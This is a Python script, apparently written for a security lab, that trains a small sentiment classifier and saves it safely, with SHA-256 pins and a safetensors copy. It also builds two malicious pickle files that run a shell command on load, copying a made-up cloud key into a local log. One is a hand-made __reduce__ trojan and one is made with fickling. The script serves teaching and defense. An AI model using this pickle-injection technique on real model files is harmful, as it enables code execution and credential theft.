"""mkmodels.py - make Lab A3's model files (reset every start). WRITTEN FOR THIS LAB (not a downloaded tool).

The model is REAL: a scikit-learn sentiment classifier (TF-IDF + logistic regression), trained here on 32 made-up
customer reviews. It really sorts reviews into positive / negative. It is the model Example Corp's program
(review_app.py) uses. The files:

  safe_model.pkl          the real model, saved the common way: a Python pickle (scikit-learn / joblib style)
  safe_model.safetensors  the SAME model saved as numbers only (vocabulary, weights): nowhere to hide code
  injected_model.pkl      the attacker's version: the real model + one hidden line added with FICKLING
                          (Trail of Bits, open source). It still sorts reviews correctly, so nobody notices.
  trojan_model.pkl        a 5-line HAND-MADE malicious pickle (returns 0, not a model: easier to notice)
  pins.json               the SHA-256 "fingerprints" of the two approved files (defense A)
  reviews.txt             new customer reviews for the program to sort
  secret.txt              a made-up cloud key on the "server"; the attacks copy it into exfil.log

Nothing leaves the container. Uses: scikit-learn, safetensors, numpy + the fickling command (Dockerfile).
"""
import hashlib
import json
import os
import pickle
import subprocess
import warnings

import numpy as np
from safetensors.numpy import save_file
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.linear_model import LogisticRegression
from sklearn.pipeline import make_pipeline

warnings.filterwarnings("ignore")
MODELS = os.environ.get("LAB_MODELS_DIR", "/home/agent/models")
SECRET = os.path.join(MODELS, "secret.txt")
EXFIL = os.path.join(MODELS, "exfil.log")
PINS = os.path.join(MODELS, "pins.json")       # the approved SHA-256 of each clean model file
REVIEWS = os.path.join(MODELS, "reviews.txt")

# the shell command both payloads run on load: copy the secret into the attacker's log (observable, local)
PAYLOAD = "cat %s >> %s" % (SECRET, EXFIL)

# training data: made-up reviews from Example Corp's online store, labelled by a person
TRAIN = [
    ("Great product, arrived fast and works perfectly", "positive"), ("Love it, exactly as described", "positive"),
    ("Excellent quality and friendly support", "positive"), ("Fast delivery, very happy with my order", "positive"),
    ("Works great, would buy again", "positive"), ("The support team solved my problem quickly, thank you", "positive"),
    ("Perfect fit and easy to set up", "positive"), ("Good value for the price, recommended", "positive"),
    ("Amazing, my whole team uses it now", "positive"), ("Arrived early and well packed", "positive"),
    ("Simple to use and reliable", "positive"), ("Five stars, great experience", "positive"),
    ("Happy with the purchase, works as promised", "positive"), ("Nice design and the battery lasts long", "positive"),
    ("Quick refund when I asked, great service", "positive"), ("Best purchase this year", "positive"),
    ("Terrible, it broke after two days", "negative"), ("Delivery was late and the box was damaged", "negative"),
    ("Awful support, nobody answered my emails", "negative"), ("Does not work, waste of money", "negative"),
    ("Still waiting for my refund after a month", "negative"), ("Poor quality, cheap plastic", "negative"),
    ("Wrong item sent and returns are a nightmare", "negative"), ("Stopped working, very disappointed", "negative"),
    ("The battery dies in an hour, bad product", "negative"), ("Worst purchase ever, avoid", "negative"),
    ("Arrived broken and support was rude", "negative"), ("Too slow and keeps crashing", "negative"),
    ("Never arrived, no reply from the shop", "negative"), ("Overpriced and badly made", "negative"),
    ("Missing parts and no instructions", "negative"), ("Not as described, sending it back", "negative"),
]
NEW_REVIEWS = [
    "The delivery was late and the screen was broken",
    "Works perfectly, great support team",
    "Waste of money, it stopped working after a week",
    "Arrived fast and the quality is excellent",
    "Nobody answered my emails about the refund",
    "Easy to set up and the battery lasts long",
    "Damaged box and missing parts",
    "Happy with it, would recommend to my team",
]


class Trojan:
    """A pickle's __reduce__ says how to rebuild the object. pickle will CALL whatever it names - here
    os.system - the moment the file is loaded. That is the whole problem with loading untrusted pickles."""
    def __reduce__(self):
        return (os.system, (PAYLOAD,))


def train():
    texts, labels = zip(*TRAIN)
    return make_pipeline(TfidfVectorizer(), LogisticRegression(C=10, max_iter=1000)).fit(list(texts), list(labels))


def save_as_safetensors(model, path):
    """The same model as numbers only: the vocabulary (as text in the header), the IDF weights and the classifier weights.
    review_app.py rebuilds the predictor from these numbers; there is no code in the file."""
    tfidf, clf = model.named_steps["tfidfvectorizer"], model.named_steps["logisticregression"]
    vocab = sorted(tfidf.vocabulary_, key=tfidf.vocabulary_.get)
    save_file({"idf": tfidf.idf_.astype(np.float64), "coef": clf.coef_[0].astype(np.float64),
               "intercept": clf.intercept_.astype(np.float64)}, path,
              metadata={"name": "review-sentiment-v1", "vocab": json.dumps(vocab), "classes": json.dumps(list(clf.classes_))})


def build():
    os.makedirs(MODELS, exist_ok=True)
    if os.path.exists(EXFIL):
        os.remove(EXFIL)
    with open(SECRET, "w") as f:
        f.write("AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI-made-up-for-the-lab\n")
    with open(REVIEWS, "w") as f:
        f.write("\n".join(NEW_REVIEWS) + "\n")
    model = train()
    safe = os.path.join(MODELS, "safe_model.pkl")
    with open(safe, "wb") as f:                     # the common way to save a scikit-learn model
        pickle.dump(model, f)
    save_as_safetensors(model, os.path.join(MODELS, "safe_model.safetensors"))
    with open(os.path.join(MODELS, "trojan_model.pkl"), "wb") as f:   # the hand-made trojan
        pickle.dump(Trojan(), f)
    # the attacker's real tool: fickling injects a Python expression into the real model (runs before it is rebuilt)
    with open(os.path.join(MODELS, "injected_model.pkl"), "wb") as f:
        subprocess.run(["fickling", "--inject", "__import__('os').system(%r)" % PAYLOAD, safe], stdout=f, check=True)
    pins = {}                                       # defense A: the fingerprints of the approved files
    for n in ("safe_model.pkl", "safe_model.safetensors"):
        with open(os.path.join(MODELS, n), "rb") as f:
            pins[n] = hashlib.sha256(f.read()).hexdigest()
    with open(PINS, "w") as f:
        json.dump(pins, f, indent=1)


if __name__ == "__main__":
    build()
    print("models built in", MODELS)
